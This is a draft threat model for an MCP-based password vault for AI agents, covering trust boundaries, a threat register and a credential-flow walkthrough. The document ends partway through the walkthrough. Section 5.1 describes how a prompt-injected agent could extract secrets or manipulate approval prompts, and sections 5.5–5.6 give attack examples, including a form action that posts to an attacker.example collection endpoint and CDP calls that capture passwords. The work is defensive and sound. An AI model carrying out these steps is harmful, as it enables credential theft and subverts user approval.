# VaultMCP Threat Model, Trust Boundaries, and No-Recovery Policy

- **Status:** Draft for Phase 1 security review (issue #2; parent plan #1)
- **Scope:** VaultMCP v1
- **Audience:** Maintainers, security reviewers, and contributors implementing Phases 2–5
- **Companion specifications:** [Vault Format v1](../specs/vault-format-v1.md) (`docs/specs/vault-format-v1.md`) — vault binary format, KDF parameters, AEAD AAD layout, and conflict-resolution rules; [Protected Delivery Protocol v1](../specs/protected-delivery-protocol.md) (`docs/specs/protected-delivery-protocol.md`) — MCP tool contract, approval protocol, and protected delivery channel

This document defines VaultMCP's protected assets, trust boundaries, adversary classes, threat register, cloud-browser residual risks, motivating credential-flow walkthrough, security invariants mapped to Phases 2–5, and the explicit zero-knowledge no-recovery policy. It must be reviewed and signed off before vault implementation stores any real credentials.

---

## 1. System Overview and Data Flow

VaultMCP is a zero-knowledge password vault built for AI agents. The encrypted vault resides in the user's own Google Drive (`appDataFolder`). Local cryptographic operations execute inside a Rust-to-WebAssembly (WASM) core. A minimal management Web/PWA handles vault creation, login management, and encrypted export/import. A local, user-controlled MCP server exposes metadata-only discovery (`list_logins`) and approval-gated credential delivery (`request_fill`) without returning secret values over the MCP protocol.

```mermaid
flowchart TB
    User["User (Master Password & Approval Decisions)"]
    Agent["AI Agent / MCP Client (Untrusted with secrets)"]
    Drive["Google Drive appDataFolder (Honest-but-curious / untrusted bytes)"]

    subgraph Device["User-Controlled Host"]
        subgraph PWA["TB-3: Management Web/PWA (Verified origin, untrusted storage)"]
            UI["Vault UI & OAuth (PKCE, drive.appdata)"]
        end

        subgraph Broker["TB-4: MCP Server & Approval UI"]
            MCP["MCP Endpoints: list_logins, request_fill"]
            Auth["Agent Auth, Revocation Store & Audit Log"]
            Approval["Per-Use Approval UI"]
        end

        subgraph Crypto["TB-2: Rust/WASM Crypto Core"]
            KDF["Argon2id + XChaCha20-Poly1305 + Zeroize"]
        end
    end

    subgraph Delivery["TB-5: Protected Credential Delivery Channel"]
        Chan["Single-use, origin-pinned transport"]
    end

    subgraph Browsers["TB-6: Target Browsers"]
        LocalB["TB-6a: User Local Browser"]
        CloudB["TB-6b: Agent Cloud Browser (Isolated sign-in)"]
    end

    User -->|"Master password (unlock only)"| Crypto
    User -->|"Explicit single-use approval"| Approval
    UI <-->|"In-memory calls"| Crypto
    UI <-->|"HTTPS + OAuth (ciphertext only)"| Drive
    MCP <-->|"Metadata only / decrypted on approval"| Crypto
    MCP <--> Auth
    MCP <--> Approval
    Agent <-->|"MCP (metadata & result only)"| MCP
    Broker -->|"Origin-verified secret injection"| Chan
    Chan --> LocalB
    Chan --> CloudB
    Drive <-->|"Encrypted vault file (versioned ciphertext)"| Broker
```

### Core Flows

1. **Vault lifecycle and Drive sync:** The PWA or local broker authenticates to Google OAuth with the minimum scope (`https://www.googleapis.com/auth/drive.appdata`) and downloads/uploads a single encrypted vault artifact (`vault.vmcp`), using Drive-managed revision history of that single ciphertext (no separate version-history file format exists) and opaque `vault.conflict-<random_hex>.vmcp` copies on sync conflict. Plaintext credentials, usernames, origins, and labels never leave the client unencrypted.
2. **Metadata discovery (`list_logins`):** An authenticated, non-revoked AI agent calls `list_logins` (agent bearer-token authentication and local revocation are checked fail-closed before revealing `vault_locked` or any other vault state). When the vault is unlocked in a user session, the broker queries a metadata-only 5-field projection (`id`, `label`, `origins`, `account_identifier`, `tags`, with `truncated` at the 500-item cap) from the WASM core that excludes secret fields at the type level. When locked, the call fails closed.
3. **Approval-gated credential fill (`request_fill`):** The agent supplies `login_id`, `target_url`, `browser_target`, and untrusted `intent_summary` (plus optional `submit_mode`, required to be `"atomic_fill_and_submit"` for `cloud_browser`). The broker validates agent bearer-token authentication and local revocation (before checking `vault_locked`), vault state, and exact HTTPS origin syntax, then prompts the user via the Approval UI. Only after explicit single-use approval does the broker re-check revocation/expiry, retrieve the secret from the WASM core, verify the live browser page's exact origin, HTTPS scheme, and `<form action>` origin, inject the credential over the protected delivery channel, zeroize transient buffers, and return a secret-free result with `status` ∈ `{"filled", "denied", "failed"}` and paired `error_code` (`null` on `"filled"`, `approval_denied`/`approval_timeout` on `"denied"`, or another terminal error code on `"failed"` per [protected-delivery-protocol.md](../specs/protected-delivery-protocol.md) §3.4–§3.6) to the agent.
4. **Auditing and revocation:** Every discovery, approval prompt, decision, fill outcome, lockout, and revocation change is appended to a local, tamper-evident, hash-chained audit log containing zero secret values. Agents authenticate with 256-bit CSPRNG bearer tokens (shown once at enrollment); the local broker stores only salted SHA-256 hashes verified in constant time. Revoking an agent or login persists across restarts, takes effect immediately locally (including cancelling in-flight approvals), and propagates across devices on the next vault sync (eventual consistency). Agent revocation is permanently terminal per `agent_id` in v1.

### Boundary Crossing Rules (Allowed vs. Forbidden)

| Crossing | Allowed Data | Forbidden Data |
| --- | --- | --- |
| `TB-1 → TB-2` (User → Crypto core) | Master password during unlock or rotation; explicit lock command | Storing or forwarding master password outside volatile unlock input |
| `TB-2 → TB-3` (Crypto core → PWA) | Ciphertext blobs for Drive sync/export; in-memory decrypted entries while unlocked | Persisting keys, master password, or decrypted entries in browser storage |
| `TB-3 / TB-4 → TB-8` (Client → Drive) | Opaque authenticated ciphertext (`vault.vmcp`, Drive-managed revisions of that single file, and opaque `vault.conflict-<random_hex>.vmcp` copies on conflict) | Plaintext passwords, usernames, origins, labels, notes, or descriptive filenames |
| `TB-4 → TB-7` (Broker → Agent) | Metadata-only records (`list_logins`); bounded fill status enums (`request_fill`) | Passwords, secret notes, key material, OAuth tokens, raw errors/stack traces |
| `TB-4 → TB-5 → TB-6` (Broker → Browser) | Single-use, origin-pinned credential fill bound to live HTTPS origin and `<form action>` | Unverified injection, cross-origin iframe fills, HTTP downgrades, replayed tickets |

---

## 2. Protected Assets

| Asset | Description | Storage / Lifetime | Primary Properties | Compromise Impact |
| --- | --- | --- | --- | --- |
| **Master password** | User-memorized secret used to derive vault encryption keys | User memory; transient WASM input buffer during unlock/rotation only; never persisted | Confidentiality | Full vault compromise; permanent offline brute-force exposure of Drive ciphertext |
| **Derived master keys** | Keys derived via Argon2id from master password and salt | Volatile WASM linear memory only during an unlocked session; zeroized on lock/drop/unload | Confidentiality, Integrity | Full decryption or silent tampering of all vault entries until rotated |
| **Plaintext login credentials** | Passwords and any secret fields attached to login entries | Encrypted at rest inside vault ciphertext; decrypted only in broker memory after approval and cleared post-fill | Confidentiality, Integrity | Direct account takeover on the target service |
| **Vault metadata** | Target origins, user-defined labels, usernames/account identifiers, item IDs | Encrypted inside vault ciphertext on Drive; served only from an unlocked session | Confidentiality, Integrity | Privacy leakage (services used, account inventory), targeted phishing, and multi-account confusion |
| **Google OAuth tokens** | Short-lived access token and refresh token scoped strictly to `drive.appdata` | In-memory / OS-appropriate secure session handling; never cached by Service Worker or exposed to agents | Confidentiality, Integrity | Unauthorized read, overwrite, rollback, or deletion of encrypted Drive vault blobs |
| **Agent credentials** | Per-agent 256-bit CSPRNG MCP bearer tokens (shown once at enrollment) | Agent holds its bearer token; local broker stores only `(agent_id, salt, SHA-256(salt \|\| token), status_cache)` and verifies in constant time before checking vault lock state | Confidentiality, Integrity | Impersonation of an authorized agent to enumerate metadata (when unlocked) or trigger approval spam |
| **Audit logs** | Tamper-evident hash-chained record of security events (no secret material) | Local persistent broker storage | Integrity, Availability | Loss of forensic visibility, undetected tampering, or inability to diagnose unauthorized fill attempts |
| **Approval tokens / fill tickets** | Single-use authorization binding agent, login ID, exact origin, browser target, and expiry | Volatile broker memory; short TTL; invalidated on use, denial, timeout, or revocation | Integrity, Confidentiality | Replay or redirection of an approved fill to a different origin, account, or session |
| **Local revision watermark** | Highest authenticated vault revision observed locally | Local broker/PWA persistent metadata (non-secret version counter / hash) | Integrity | Enables silent rollback/downgrade of Drive ciphertext to an older revision |

---

## 3. Trust Boundaries

| ID | Boundary | Trust Level | Responsibilities & Assumptions | Cross-Boundary Rules |
| --- | --- | --- | --- | --- |
| **TB-1** | User + master password | Trusted | Enters master password, inspects approval prompts, approves/denies fills, safeguards encrypted exports | Master password never leaves the local unlock session; never sent to Drive, agents, or remote servers |
| **TB-2** | Rust/WASM cryptographic core | Trusted for local crypto execution | Argon2id KDF, XChaCha20-Poly1305 AEAD, CSPRNG nonces/salts, AAD binding, secret zeroization, type-safe metadata-only projection | Only accepts raw secret inputs on explicit user action; never logs or formats secrets; returns secrets only to TB-4 after verified approval |
| **TB-3** | Management Web/PWA runtime | Trusted while loaded from verified origin; **untrusted persistent storage** | Vault creation, CRUD, search, encrypted export/import, Google OAuth (PKCE, `drive.appdata`) | Strict CSP; Service Worker caches static shell only; zero persistence of master password, derived keys, or decrypted vault state in Web Storage, IndexedDB, or cookies |
| **TB-4** | MCP server + Approval UI | Trusted local / user-controlled broker | Authenticates agents, enforces revocations, serves metadata-only responses, gates decryption behind explicit per-use approval, writes hash-chained audit log | Never exposes unlock, export, secret-read, or revocation-mutation tools over MCP; never passes plaintext secrets back to TB-7 |
| **TB-5** | Protected credential delivery channel | Trusted transport | Delivers approved credentials directly from TB-4 to the target browser sign-in form with origin and form-action checks | Authenticated, encrypted, replay-resistant, single-use; fails closed on any origin, scheme, or form-action mismatch |
| **TB-6a** | Target browser — user's local browser | User-controlled environment; **page content untrusted** | Renders target site login form and receives injected credentials under user oversight | Live origin, HTTPS, and `<form action>` verified immediately pre-fill; compromised pages or cross-origin iframes cannot redirect fill |
| **TB-6b** | Target browser — agent's cloud browser | **Partially untrusted runtime**; page content untrusted | Executes agent browsing tasks and receives sign-in state for authenticated work | Requires pre-handoff sign-in isolation or atomic fill-and-submit with agent control suspended; residual runtime exposure is explicitly documented in Section 4 |
| **TB-7** | AI agent / MCP client | **Explicitly untrusted with secrets** | Lists login metadata to pick an account, requests fills, receives pass/fail status | Treated as curious, buggy, or prompt-injected; receives zero secret values over MCP, errors, or logs |
| **TB-8** | Google Drive `appDataFolder` | Honest-but-curious / potentially compromised | Stores opaque, authenticated ciphertext (`vault.vmcp`, Drive-managed revisions of that file, and opaque `vault.conflict-<random_hex>.vmcp` conflict copies) | **Hard mandate:** holds ciphertext only. No plaintext origins, labels, usernames, notes, or filenames may be stored on Drive |

---

## 4. Protocol-Level Blindness vs. Browser-Level Isolation

VaultMCP makes a sharp distinction between what the **MCP protocol guarantees unconditionally** and what **cloud-browser isolation provides as defense-in-depth**:

- **Protocol-level secret blindness (hard guarantee — MCP channel):**
  The MCP server (`TB-4`) structurally prevents secrets from crossing back to the agent (`TB-7`). `list_logins` operates on a metadata-only type that cannot carry secret fields. `request_fill` never returns credential bytes, lengths, prefixes, hashes, or debug traces—only a bounded status enum and non-secret reason code. Error handlers, exception stack traces, and audit logs redact all secret and token fields. Assuming TB-2 and TB-4 are not compromised, an AI agent cannot extract a password through the MCP protocol.
- **Browser-level isolation (defense-in-depth — cloud browser boundary):**
  Once a credential is injected into a live web page inside a cloud browser (`TB-6b`), the MCP boundary no longer contains the bytes. If the AI agent retains live JavaScript evaluation, Chrome DevTools Protocol (CDP) access, network request interception, DOM inspection, or screenshot capture on that page during credential fill, **the agent can directly observe the plaintext password** (for example, via `input.value`, `Network.getRequestPostData`, event listeners, or an unmasked field/screenshot).

### Mandatory Cloud Browser Mitigations

Any cloud browser connector used with VaultMCP **must** implement origin pinning plus at least one of the two isolation modes below:

1. **Pre-handoff sign-in isolation (preferred):** The credential broker opens or controls a detached, agent-inaccessible sign-in context, performs the origin-verified fill and login submission, clears temporary credential buffers, and hands only the resulting authenticated browser session (cookies/session state, with the login form already navigated away) to the agent.
2. **Atomic fill-and-submit (when pre-handoff is impossible):** Before delivering the credential, the connector pauses/suspends all agent control hooks (JS execution, CDP events, DOM/accessibility snapshots, network capture, and screenshots), verifies exact origin, HTTPS, and form `action` origin, injects the credential into a password-masked field, triggers form submission, waits for navigation off the login form (or clears the field on failure), and only then resumes agent control.
3. **Origin pinning (always required):** Cloud browser fills verify exact scheme (`https://`), canonical host (no suffix or lookalike matching), port, and form `action` origin immediately before injection. HTTP pages, cross-origin form actions, and unverified iframes fail closed.

> **Residual risk notice:** Even with atomic fill-and-submit, a compromised cloud browser provider, host hypervisor, or persistent script or third-party add-on already injected into the target page prior to suspension can still observe the credential at submission time. Users must treat cloud browser fills as inherently higher risk than local browser fills and only authorize credentials for accounts whose risk profile permits cloud browser execution.

### Control Strength Comparison

| Surface / Attack Vector | Local Browser (`TB-6a`) | Cloud Browser (`TB-6b`) | Assurance Level |
| --- | --- | --- | --- |
| MCP protocol responses, errors, and logs | Broker enforces metadata-only types and status enums | Broker enforces metadata-only types and status enums | **Hard guarantee** (protocol-level) |
| Live JS / CDP / network interception during fill | Isolated from MCP agent unless agent holds separate local OS/browser privileges | Exposed unless pre-handoff isolation or atomic suspension blocks agent hooks | **Defense-in-depth** |
| DOM read-back after fill | Password-masked field navigated away on submit | Mitigated by pre-handoff sign-in or atomic submit + navigation before resume | **Defense-in-depth** |
| Screenshot / accessibility tree capture | Broker never captures or transmits screenshots to MCP | Must suspend streaming/snapshot APIs during fill window | **Defense-in-depth** |
| Underlying runtime / host compromise | User-controlled host (OS compromise out of scope) | Third-party host/hypervisor can observe submitted plaintext | **Residual risk (accepted if user opts in)** |
| Recommended account sensitivity | Suitable for general and high-value accounts | Restrict to accounts appropriate for cloud-execution risk | Operational guidance |

---

## 5. Adversary Classes and Concrete Attack Paths

### 5.1 Curious, Buggy, or Prompt-Injected AI Agent

An agent may act out of unintended curiosity, a software bug, or prompt injection embedded in web pages, emails, or documents.

- **MCP parameter probing & smuggling:** Agent sends malformed login IDs, oversized strings, SQL/JSON/template payloads, or crafted `origin` / `target_url` values to `list_logins` or `request_fill` hoping to trigger unredacted errors, path traversal, or secret echoing.
- **Error-message / log-leak extraction:** Agent triggers panics, validation errors, timeouts, or network failures expecting stack traces, HTTP client debug logs, or serialized structs containing passwords, OAuth tokens, or agent secrets.
- **Timing and side-channel probing:** Agent issues repeated `request_fill` or lookup calls to infer password length, character-by-character match, vault item count while locked, or whether a given username exists.
- **DOM read-back and screenshot capture:** After a fill succeeds (or during fill), agent inspects `document.querySelector('input[type="password"]').value`, registers an `input`/`submit` listener, reads network POST bodies, or captures screenshots.
- **Approval prompt social engineering:** Prompt-injected agent supplies deceptive rationale or mislabeled context (e.g., claiming an urgent login to an official service) or fires rapid repeated `request_fill` calls to induce approval fatigue and trick the user into approving the wrong account or a malicious origin.
- **Replay and parameter swap:** Agent attempts to reuse an approval ID from an earlier fill or alter the target origin after the user begins inspecting the prompt.

### 5.2 Cloud Storage Provider (Google Drive)

Google Drive (`TB-8`) is treated as honest-but-curious or potentially compromised (insider access, subpoena, or compromised Google account).

- **Byte inspection and metadata leakage:** Provider inspects file contents, filename, MIME type, description, and custom `appProperties` to learn which websites the user holds accounts on, account labels, usernames, or password hints.
  - **Mandate:** Google Drive **must hold only encrypted vault ciphertext**. No plaintext metadata (origins, labels, usernames, notes, or item titles) may ever be written to Drive file bytes, filenames, descriptions, or custom properties. Metadata is served solely from an unlocked local vault session.
- **Ciphertext modification or truncation:** Provider flips bits, truncates `vault.vmcp`, swaps header bytes, or substitutes a crafted blob to cause silent corruption, downgrade KDF parameters, or induce decryption bypass.
- **Rollback / stale-revision replay:** Provider serves an older valid ciphertext revision (e.g., before a compromised password was rotated or a login was revoked/deleted) to force reuse of stale credentials.
- **Deletion or withholding of `vault.vmcp`:** Provider deletes or withholds `vault.vmcp` from `appDataFolder` (e.g., returning HTTP 404). A client treating "not found" as a fresh first-run account would discard its local watermark and silently re-initialize an empty vault, breaking rollback resistance and risking loss of access to recovery state.
- **Traffic and access-pattern correlation:** Provider observes upload timestamps, ciphertext file size changes, and access frequency to infer when the user adds/edits accounts or approves sessions.

#### Drive `appDataFolder` Metadata Mandate

| Category | Permitted on Google Drive | Forbidden on Google Drive |
| --- | --- | --- |
| File payload | Authenticated ciphertext (`vault.vmcp`, with Drive-managed revisions of that single file; no separate version-history file format) and opaque `vault.conflict-<random_hex>.vmcp` copies on sync conflict | Plaintext credentials, notes, JSON backups, or unencrypted indexes |
| File metadata | Fixed opaque filename (`vault.vmcp`, and opaque `vault.conflict-<random_hex>.vmcp` on conflict per [vault-format-v1.md](../specs/vault-format-v1.md) §9.5), generic binary MIME type, Drive-managed revision ID | Origin hostnames, account labels, usernames, email addresses, timestamps, revision counters, client IDs, or user notes in filename, `description`, or `appProperties` |
| API access | `spaces=appDataFolder` using scope `https://www.googleapis.com/auth/drive.appdata` | Broad Drive scopes (`drive`, `drive.file`, etc.) or visible user folders |

Metadata (origins, labels, usernames, item IDs) is decoded solely inside an unlocked local session and is never queried from Drive directly.

#### Optimistic Concurrency and Rollback Detection

When syncing, the client tracks a local monotonic revision watermark (highest authenticated revision number and content hash seen locally). Uploads use optimistic concurrency so concurrent edits from two devices trigger an explicit conflict rather than silently overwriting changes. Downloads whose authenticated revision falls below the local watermark are rejected closed and surfaced for user review. If `vault.vmcp` is missing or deleted from `appDataFolder` (e.g., HTTP 404) while a local watermark exists, the client treats the condition identically to rollback (`SUSPECTED_ROLLBACK` per [vault-format-v1.md](../specs/vault-format-v1.md) §9.2–§9.3): hard stop, alert the user, preserve the local encrypted cache and watermark, and require explicit user action to restore from an offline encrypted export (Section 9) or intentionally re-initialize a new vault.

### 5.3 Network Attacker

An active network adversary positioned between the user's host, Google Drive/OAuth, the MCP broker, or the target browser delivery channel.

- **MITM on Google Drive sync:** Intercepts, inspects, injects, or drops vault upload/download requests to tamper with encrypted blobs or cause silent sync failures.
- **OAuth redirect interception / token theft:** Steals authorization codes, performs CSRF/state fixation during login, or injects broader scopes beyond `drive.appdata`.
- **MCP transport eavesdropping or hijacking:** Sniffs or spoofs unencrypted/unauthenticated MCP traffic to impersonate an authorized agent, enumerate metadata during an unlocked session, or inject unauthorized `request_fill` requests.
- **Credential delivery channel interception:** Intercepts or replays credentials in transit between TB-4 and TB-6 (`TB-5`), or swaps the target session binding during fill.

### 5.4 Device Theft / Local Compromise

An attacker gains physical or local-user access to the user's device.

- **Cold device (vault locked):** Attacker steals a powered-off or locked laptop/phone and extracts disk contents, Drive cache, or browser profiles. With no plaintext credentials or keys persisted, security reduces to Argon2id brute-force resistance against the master password.
- **Warm device (vault unlocked in memory):** Attacker accesses a running, unlocked device before idle auto-lock triggers and dumps process memory, browser/WASM heap, or immutable JavaScript string allocations holding decrypted entries or derived keys.
- **Browser storage forensics:** Attacker inspects `localStorage`, `sessionStorage`, `IndexedDB`, Cache Storage / Service Worker caches, cookies, browser history, form autofill caches, crash dumps, or OS clipboard after a PWA session closes.

> Active OS kernel compromise, root/administrator malware, or a live keylogger running on the user's unlocked host is outside v1's security boundary (see Section 10).

### 5.5 Malicious or Spoofed Website

An attacker controls a web page the agent visits or tricks the user/agent into authenticating against.

- **Phishing lookalike and matching bypass:** Uses visually similar domains, IDN homographs, or suffix/subdomain tricks (e.g., `portal.utility.example.attacker.example` matching `portal.utility.example`) to request and harvest a legitimate login.
- **Open redirect / TOCTOU swap:** Presents a benign origin during `request_fill` and user approval, then redirects the tab to an attacker-controlled origin in the window between approval confirmation and credential injection.
- **Cross-origin iframe injection:** Embeds an attacker-controlled login iframe inside a legitimate domain (or vice versa) so naive page-origin checks approve the top-level URL while filling credentials into a different frame origin.
- **Compromised `<form action>` or JS submit hijack:** Modifies `<form action="https://attacker.example/collect">` on a compromised legitimate page or intercepts the `submit` event to exfiltrate the injected credential.

#### Canonical Origin Matching Edge Cases

Pre-fill verification must reject all of the following mismatches by parsing and comparing canonical `(scheme, punycode_host, effective_port)` tuples strictly:

- **Suffix / subdomain spoofing:** `portal.utility.example.attacker.example` or `evil-utility.example` compared against `portal.utility.example`.
- **Scheme downgrade:** `http://portal.utility.example` when the vault entry specifies `https://portal.utility.example`.
- **Unexpected port:** `https://portal.utility.example:8443` when the entry pins default port `443`.
- **IDN homographs / visual lookalikes:** Mixed-script or punycode lookalike domains are normalized before comparison and never matched loosely.
- **Relative vs. cross-origin form actions:** A relative action (e.g., `/login/submit`) resolves against the verified frame origin; an explicit cross-origin action (e.g., `https://sso-other.example/post`) fails closed unless explicitly configured and approved as the target origin.

### 5.6 Compromised or Shared Cloud Browser Runtime

The target browser runs remotely in an agent-controlled or multi-tenant cloud container (`TB-6b`).

- **Live JS / CDP interception:** Agent or co-resident script invokes `Runtime.evaluate`, `DOM.getDocument`, or CDP `Network.getRequestPostData` to capture the plaintext password as it is typed or submitted.
- **Screenshot / accessibility tree leakage:** Cloud browser continuously streams screenshots, video frames, or accessibility trees to the agent or vendor logs during fill (especially dangerous if a field is momentarily unmasked or a "show password" toggle is active).
- **Pre-planted page observers:** Before atomic fill begins, the agent injects a `MutationObserver`, `input` listener, or monkey-patched `fetch`/`XMLHttpRequest`/`FormData` hook that persists on the page and forwards the submitted credential to an attacker or agent-readable endpoint once agent control resumes.
- **Shared container / runtime telemetry:** Browser vendor logs, crash reporters, swap files, or neighboring tenant processes in an inadequately isolated container inspect memory or outbound form traffic.

---

## 6. Threat Register

Every threat below carries one of three explicit dispositions: **Mitigated** (concrete control enforces the invariant), **Partially mitigated** (primary controls reduce exposure, with residual risk documented), or **Accepted / Out of scope for v1** (explicit rationale).

### Disposition Summary

| Disposition | Count | Threat IDs |
| --- | --- | --- |
| **Mitigated** | 15 | T-01, T-02, T-06, T-07, T-08, T-09, T-12, T-13, T-14, T-15, T-16, T-18, T-20, T-21, T-22 |
| **Partially mitigated** | 6 | T-03, T-04, T-05, T-10, T-17, T-23 |
| **Accepted / Out of scope for v1** | 3 | T-11, T-19, T-24 |
| **Total** | **24** | T-01 through T-24 |

| ID | Adversary | Threat | Disposition | Control / Residual Risk / Rationale |
| --- | --- | --- | --- | --- |
| **T-01** | Agent (5.1) | Direct secret extraction via MCP tool arguments or return types | **Mitigated** | `list_logins` uses a metadata-only type excluding secrets; `request_fill` returns bounded status enum only; no MCP tool exists for unlock, export, raw secret read, or revocation edits. |
| **T-02** | Agent (5.1) | Secret or token leakage via error messages, stack traces, or logs | **Mitigated** | Secret structs implement `Zeroize`/`ZeroizeOnDrop` and redacted `Debug`; structured error mapping returns generic codes to MCP; HTTP/broker logs forbid secret and token serialization. |
| **T-03** | Agent (5.1) | Timing or length side-channels revealing secret values | **Partially mitigated** | Broker rejects unapproved/locked requests before decryption and returns uniform status messages; constant-time crypto primitives are used inside TB-2. **Residual risk:** minor wall-clock differences during browser navigation/submit after approval may reveal whether authentication succeeded, which is already returned to the agent. |
| **T-04** | Agent (5.1) | Post-fill DOM read-back or screenshot capture in local browser | **Partially mitigated** | Credentials injected into `type="password"` fields with direct submit navigation; broker does not send screenshots to MCP. **Residual risk:** if an agent is also granted unrestricted local desktop/browser accessibility or screenshot tools, it may observe screen state independently of VaultMCP. |
| **T-05** | Agent (5.1) | Social-engineering approval prompt or inducing approval fatigue | **Partially mitigated** | Approval UI displays trusted, vault-sourced fields (authenticated agent name, exact target origin, login label, account identifier, browser target) distinct from untrusted agent-supplied rationale; rate limiting and cooldown on repeated denials/requests. **Residual risk:** a fatigued or inattentive user can still manually approve a misleading request. |
| **T-06** | Agent (5.1) | Approval token replay or parameter swap after user approval | **Mitigated** | Single-use approval ticket binds agent ID, login ID, canonical origin, browser target, and short TTL; invalidated immediately on use, denial, timeout, or revocation; live revocation re-checked at approval completion. |
| **T-07** | Google Drive (5.2) | Inspection of vault plaintext credentials | **Mitigated** | Client-side encryption via XChaCha20-Poly1305 with Argon2id-derived key before upload; keys never leave TB-2. |
| **T-08** | Google Drive (5.2) | Leakage of plaintext metadata (origins, labels, usernames) in Drive | **Mitigated** | All metadata resides strictly inside the encrypted vault payload; Drive receives opaque ciphertext filename and zero plaintext metadata in descriptions or `appProperties`. Metadata is served only from an unlocked local session. |
| **T-09** | Google Drive (5.2) | Ciphertext modification, truncation, or header/parameter tampering | **Mitigated** | Authenticated XChaCha20-Poly1305 AEAD binds format version, vault UUID, monotonic revision, KDF parameters, and parent hash in AAD; any tampering fails authentication closed. |
| **T-10** | Google Drive (5.2) | Serving stale/rolled-back ciphertext revision, or deleting/withholding `vault.vmcp` | **Partially mitigated** | Client maintains a local monotonic revision watermark, rejects Drive payloads older than the known revision, and treats a missing/deleted `vault.vmcp` (HTTP 404) with a pre-existing local watermark as `SUSPECTED_ROLLBACK` (hard stop, preserve local encrypted cache/watermark, require explicit user restore from offline encrypted export or intentional re-initialization per [vault-format-v1.md](../specs/vault-format-v1.md) §9.2–§9.3). First-seen unlock UI on a new device should display `revision` and KDF parameters `(m, t, p)` to support out-of-band verification (P1-08). **Residual risk:** a brand-new device with no local watermark cannot independently detect a rollback served by Drive during initial sync without out-of-band comparison, and Drive deletion degrades remote availability (recover via offline encrypted exports in Section 9). |
| **T-11** | Google Drive (5.2) | Traffic analysis (upload timing, ciphertext size, access patterns) | **Accepted / Out of scope for v1** | Drive inherently observes API timestamps and approximate blob size; padding may be considered post-v1, but traffic-analysis resistance against the storage host is not guaranteed in v1. |
| **T-12** | Network (5.3) | MITM tampering or eavesdropping on Google Drive API sync | **Mitigated** | TLS-verified HTTPS required for all Drive calls, combined with end-to-end AEAD authentication of `vault.vmcp` so transport compromise cannot expose or silently alter vault bytes. |
| **T-13** | Network (5.3) | OAuth redirect hijacking, CSRF, or scope creep | **Mitigated** | Authorization Code flow with PKCE and cryptographic `state` validation; OAuth scope strictly restricted to `https://www.googleapis.com/auth/drive.appdata`. |
| **T-14** | Network (5.3) | Interception or hijacking of MCP transport | **Mitigated** | Local-only loopback transport or authenticated TLS remote transport; per-agent 256-bit bearer tokens verified against salted SHA-256 hashes in constant time; unauthenticated and revoked callers fail closed immediately before exposing vault-lock state. |
| **T-15** | Network (5.3) | Interception/replay on protected credential delivery channel (TB-5) | **Mitigated** | Authenticated, encrypted transport bound to single-use, short-lived fill ticket and target session; replayed or mismatched tickets are rejected. |
| **T-16** | Device Theft (5.4) | Cold device theft (vault locked at rest) | **Mitigated** | Only Argon2id + XChaCha20-Poly1305 ciphertext exists on disk/Drive; no master password or derived key persisted; offline cracking cost governed by Argon2id parameter floors and user password entropy. |
| **T-17** | Device Theft (5.4) | Warm device theft (vault unlocked in memory) | **Partially mitigated** | Idle auto-lock, manual lock, and page-unload cleanup wipe DOM state and call WASM `lock_vault` with `Zeroize`; derived keys stay inside WASM linear memory. **Residual risk:** an attacker with immediate access to an already-unlocked device or process memory dump before lock can extract active keys or displayed entries; immutable JS strings copied during UI editing may linger briefly until GC. |
| **T-18** | Device Theft (5.4) | Browser storage forensics (`localStorage`, `IndexedDB`, Service Worker, cookies) | **Mitigated** | Zero persistence of master passwords, derived keys, or decrypted entries in Web Storage, IndexedDB, cookies, or caches; Service Worker caches static application shell only, never OAuth/Drive responses or vault state. |
| **T-19** | Device Theft (5.4) | Compromised OS kernel or active keylogger on unlocked host | **Accepted / Out of scope for v1** | Defending a user-space vault against a compromised OS kernel, root malware, or live keylogger is infeasible without trusted hardware isolation outside v1 scope. |
| **T-20** | Malicious Site (5.5) | Phishing lookalike, IDN homograph, or suffix-matching bypass | **Mitigated** | Strict canonical origin comparison (exact scheme, punycode/normalized host, port); wildcard/suffix matching is forbidden. Approval UI highlights the exact verified origin and flags mismatched or newly seen origins. |
| **T-21** | Malicious Site (5.5) | TOCTOU redirect between approval and credential fill | **Mitigated** | TB-5 re-verifies the live page's exact origin, HTTPS status, and target frame immediately before injecting the credential; any navigation or redirect aborts fill closed and logs an audit event. |
| **T-22** | Malicious Site (5.5) | Cross-origin iframe or tampered `<form action>` harvesting | **Mitigated** | Injection verifies the owning frame origin (not just top-level URL) and validates `<form action>` resolves to the approved HTTPS origin; cross-origin actions fail closed. |
| **T-23** | Cloud Browser (5.6) | Agent observing credential via live JS, CDP, network capture, or screenshots | **Partially mitigated** | Requires pre-handoff sign-in isolation (preferred) or atomic fill-and-submit with agent JS/CDP/screenshot hooks suspended, plus origin pinning. **Residual risk:** pre-planted page scripts/MutationObservers or a compromised cloud browser runtime/hypervisor can still capture credentials at submission time; browser-level isolation is defense-in-depth, not a hard protocol guarantee. |
| **T-24** | Cloud Browser (5.6) | Multi-tenant cloud browser container escape or vendor telemetry leak | **Accepted / Out of scope for v1** | VaultMCP cannot verify or harden the internal isolation of third-party cloud browser infrastructure. Users must assess provider trust before approving cloud browser fills; high-sensitivity accounts should restrict fills to the local browser. |

---

## 7. Motivating Scenario Walkthrough: Three Accounts on One Utility Portal

To verify every credential hop, consider a generic multi-account scenario: a single utility portal (`https://portal.utility.example`) where the user manages three distinct logins stored in VaultMCP:

- **Login A:** Label `Home — Main`, username `acct-home@example.com`
- **Login B:** Label `Rental Unit`, username `acct-rental@example.com`
- **Login C:** Label `Office`, username `acct-office@example.com`

### Scenario A — User's Local Browser (Hop-by-Hop)

| Hop | Component Transition | Data Sent | Security Control Applied | Secret Exposure? |
| --- | --- | --- | --- | --- |
| 1 | Agent → MCP Server (`TB-7 → TB-4`) | `list_logins(origin: "https://portal.utility.example")` + agent bearer token | Bearer-token auth (constant-time salted SHA-256) and local revocation checked fail-closed before `vault_locked` check | **No** (metadata query only) |
| 2 | MCP Server → WASM Core (`TB-4 → TB-2`) | Metadata projection request | Type-level exclusion of password/secret fields | **No** |
| 3 | MCP Server → Agent (`TB-4 → TB-7`) | 3 metadata records (`id`, `label`, `origins`, `account_identifier`, `tags`; `truncated: false`) | No secrets, notes, or Drive metadata leaked | **No** |
| 4 | Agent → MCP Server (`TB-7 → TB-4`) | `request_fill(login_id: Login B, target_url: "https://portal.utility.example/login", browser_target: "local_browser", intent_summary: "Sign in to utility portal")` (optional `submit_mode`) | Validates auth/revocation (before `vault_locked`), login eligibility, exact HTTPS origin, and rate limits | **No** |
